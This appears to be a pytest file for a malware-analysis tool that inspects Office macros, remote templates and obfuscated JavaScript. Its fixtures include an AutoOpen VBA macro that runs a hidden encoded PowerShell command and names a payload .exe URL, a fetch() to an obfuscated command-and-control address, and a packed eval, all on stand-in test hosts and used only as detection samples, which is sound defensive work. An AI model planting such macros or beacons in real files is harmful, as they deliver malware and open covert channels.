"""Office document tools (oletools) and JavaScript deobfuscation."""

from __future__ import annotations

import io
import pathlib
import zipfile

from app import blobs
from app.config import settings
from app.services import efa_svc, jsdeobf_svc, office_svc

VBA = (
    b"Sub AutoOpen()\r\n"
    b'  u = "http://payload.example.test/a.exe"\r\n'
    b'  Shell "powershell -enc " & StrReverse("olleh"), vbHide\r\n'
    b"End Sub\r\n"
)


def _docx(external: bool = True) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/'
            'content-types"><Default Extension="xml" ContentType="application/xml"/></Types>',
        )
        z.writestr(
            "word/document.xml",
            '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/'
            'wordprocessingml/2006/main"><w:body/></w:document>',
        )
        if external:
            z.writestr(
                "word/_rels/settings.xml.rels",
                '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/'
                'package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.'
                'openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                'Target="http://template.example.test/t.dotm" TargetMode="External"/>'
                "</Relationships>",
            )
    return buf.getvalue()


def test_document_kinds():
    assert office_svc.kind(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 40) == "ole"
    assert office_svc.kind(b"{\\rtf1\\ansi hello}") == "rtf"
    assert office_svc.kind(_docx()) == "ooxml"
    assert office_svc.kind(VBA, ".vba") == "vba"
    assert office_svc.kind(VBA, ".txt") == ""
    plain = io.BytesIO()
    with zipfile.ZipFile(plain, "w") as z:
        z.writestr("readme.txt", "x")
    assert office_svc.kind(plain.getvalue()) == ""
    assert office_svc.kind(b"MZ" + b"\0" * 60) == ""


async def test_macro_source_is_read_not_run():
    result = await office_svc.analyse(VBA, ext=".vba")
    assert result["status"] == "ok", result
    assert result.pop("_payloads") == []
    macro = result["macros"][0]
    assert "AutoOpen" in macro["source"] and "/" not in macro["name"] and "\\" not in macro["name"]
    assert [a["keyword"] for a in result["auto_exec"]] == ["AutoOpen"]
    assert any(s["keyword"] == "Shell" for s in result["suspicious"])
    assert any("payload.example.test" in i["keyword"] for i in result["iocs"])
    # The lean copy kept in the result drops the macro source.
    lean = blobs.lean_entry({"path": "/a.vba", "file_type": "text", "office": result})
    assert "source" not in lean["office"]["macros"][0] and lean["office"]["auto_exec"]


async def test_remote_template_is_reported():
    result = await office_svc.analyse(_docx())
    assert result["status"] == "ok", result
    assert result["external_links"] == [
        {"type": "attachedTemplate", "target": "http://template.example.test/t.dotm"}
    ]
    assert not result.get("macros")


async def test_office_refusals(monkeypatch):
    assert (await office_svc.analyse(b"MZ" + b"\0" * 50))["status"] == "error"
    assert (await office_svc.analyse(_docx(), password="a\x00b"))["status"] == "error"
    monkeypatch.setattr(settings, "office_enabled", False)
    assert (await office_svc.analyse(_docx()))["status"] == "disabled"


def test_worker_gets_a_bare_environment(monkeypatch, tmp_path):
    seen = {}

    def fake_run(args, **kwargs):
        seen["args"], seen["env"] = args, kwargs["env"]

        class Done:
            returncode = 0
            stdout = b'{"status": "ok", "errors": []}'
            stderr = b""

        return Done()

    monkeypatch.setenv("HUNTER_JWT_SECRET", "must-not-leak")
    monkeypatch.setenv("HTTPS_PROXY", "http://proxy.invalid")
    monkeypatch.setattr(office_svc.subprocess, "run", fake_run)
    assert office_svc._analyse_sync(b"x", "", 5)["status"] == "ok"
    assert "-I" in seen["args"] and seen["args"][2].endswith("office_worker.py")
    assert not any(k.startswith("HUNTER_") or "PROXY" in k.upper() for k in seen["env"])


async def test_flags_set_by_file_analysis():
    doc = await efa_svc.analyse_bytes(_docx(), "/invoice.docx")
    assert doc["is_office"] == "ooxml" and doc["_raw"] == _docx()
    js = await efa_svc.analyse_bytes(b"var a = 1;\n", "/app.js")
    assert js["script_kind"] == "js" and "is_office" not in js
    page = await efa_svc.analyse_bytes(b"<html><script>var a=1</script></html>", "/index.html")
    assert page["script_kind"] == "html"
    plain = await efa_svc.analyse_bytes(b"<html><p>hello</p></html>", "/plain.html")
    assert "script_kind" not in plain


def test_constant_folding_only_touches_literals():
    code = (
        "var u = String.fromCharCode(104,116,116,112) + atob(\"Oi8vZXZpbC50ZXN0\") + '/ga' + 'te';\n"
        'var k = x + "a" + "b";\n'
        'var n = 2 * "3" + "4";\n'
        'var m = "5" + "6" * 2;\n'
        "var f = String.fromCharCode(a, 66);\n"
        'var b = atob(secret) + atob("!!!not base64");\n'
    )
    out, counts = jsdeobf_svc._fold(code)
    assert 'var u = "http://evil.test/gate";' in out
    assert 'var k = x + "ab";' in out
    assert 'var n = 2 * "3" + "4";' in out and 'var m = "5" + "6" * 2;' in out
    assert "String.fromCharCode(a, 66)" in out and "atob(secret)" in out
    assert 'atob("!!!not base64")' in out
    assert counts["fromCharCode"] == 1 and counts["atob"] == 1


async def test_packer_and_hidden_indicators(monkeypatch):
    monkeypatch.setattr(jsdeobf_svc, "tools", lambda: {"js-beautify": True, "webcrack": False})
    packed = (
        "eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--)"
        "{d[c]=k[c]||c}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--)"
        "{if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}"
        "('0 2=1',3,3,'var||a'.split('|'),0,{}))"
    )
    result = await jsdeobf_svc.deobfuscate(packed)
    assert (
        result["status"] == "ok" and result["changed"] and result["source"].strip() == "var a = 1"
    )
    assert result["steps"][0] == {
        "name": "Packers (js-beautify)",
        "changed": True,
        "note": "p,a,c,k,e,r",
    }
    assert result["sandbox"] is False

    hidden = 'fetch(String.fromCharCode(104,116,116,112,58,47,47) + "c2.example" + ".test/x");'
    result = await jsdeobf_svc.deobfuscate(hidden)
    assert result["new_indicators"]["urls"] == ["http://c2.example.test/x"]
    assert result["new_indicators"]["hosts"] == ["c2.example.test"]


async def test_inline_scripts_of_a_page(monkeypatch):
    monkeypatch.setattr(jsdeobf_svc, "tools", lambda: {"js-beautify": True, "webcrack": False})
    html = (
        '<html><script type="application/ld+json">{"a":1}</script>'
        '<script src="x.js"></script><script>var one="a"+"b";</script>'
        "<script type='text/javascript'>var two=2;</script></html>"
    )
    result = await jsdeobf_svc.deobfuscate(html, "html")
    assert 'var one = "ab"' in result["source"] and "var two = 2" in result["source"]
    assert '"a":1' not in result["source"]
    assert (await jsdeobf_svc.deobfuscate("<p>none</p>", "html"))["status"] == "error"


def test_webcrack_runs_restricted(monkeypatch):
    seen = {}

    def fake_run(args, cwd, timeout):
        seen["args"] = args
        return 0, '{"ok": true, "code": "var a = 1;", "sandbox": true, "calls": 2}', ""

    monkeypatch.setattr(jsdeobf_svc, "_run", fake_run)
    monkeypatch.setattr(jsdeobf_svc, "tools", lambda: {"js-beautify": True, "webcrack": True})
    monkeypatch.setattr(settings, "jsdeobf_sandbox", True)
    result = jsdeobf_svc._deobfuscate_sync("var a=1", "js")
    assert result["sandbox"] is True and result["sandbox_calls"] == 2
    args = seen["args"]
    assert "--permission" in args and args[-1] == "sandbox"
    assert not any(
        a.startswith(("--allow-fs-write", "--allow-child", "--allow-worker")) for a in args
    )
    monkeypatch.setattr(settings, "jsdeobf_sandbox", False)
    jsdeobf_svc._deobfuscate_sync("var a=1", "js")
    assert seen["args"][-1] == "static"


def test_runner_keeps_the_isolate_closed():
    runner = (pathlib.Path(__file__).parent.parent / "docker" / "jsdeobf.mjs").read_text("utf-8")
    assert "new ivm.Isolate({" in runner and "memoryLimit" in runner and "timeout:" in runner
    assert "isolate.createContext()" in runner
    # Nothing of the host is handed to the isolate, and the sample is never
    # evaluated in Node itself.
    for banned in ("context.global.set", "ivm.Reference", "ivm.Callback", "node:vm", "eval("):
        assert banned not in runner.replace("context.eval(", "")
    assert "mode === 'sandbox' ? await makeSandbox() : null" in runner
